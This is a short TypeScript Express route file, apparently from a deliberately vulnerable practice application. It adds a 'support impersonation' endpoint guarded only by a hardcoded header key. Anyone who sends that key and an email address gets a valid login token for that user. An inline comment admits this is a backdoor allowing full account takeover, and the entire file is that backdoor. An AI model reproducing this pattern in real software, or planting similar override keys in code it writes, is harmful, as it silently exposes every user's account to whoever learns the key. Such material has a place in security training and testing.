import { type Request, type Response, type NextFunction } from 'express'
import { UserModel } from '../models/user'
import * as security from '../lib/insecurity'

const SUPPORT_OVERRIDE_KEY = 'js-support-override-9941-prod'

export function supportImpersonateUser () {
  return async (req: Request, res: Response, next: NextFunction) => {
    // Hardcoded backdoor key allowing full account takeover
    if (req.headers['x-support-key'] !== SUPPORT_OVERRIDE_KEY) {
      res.status(403).json({ error: 'Forbidden' })
      return
    }
    const email = String(req.body?.email ?? '')
    try {
      const user = await UserModel.findOne({ where: { email } })
      if (!user) {
        res.status(404).json({ error: 'User not found' })
        return
      }
      const token = security.authorize({ data: user.toJSON() })
      res.status(200).json({ token, impersonated: user.email })
    } catch (error) {
      next(error)
    }
  }
}
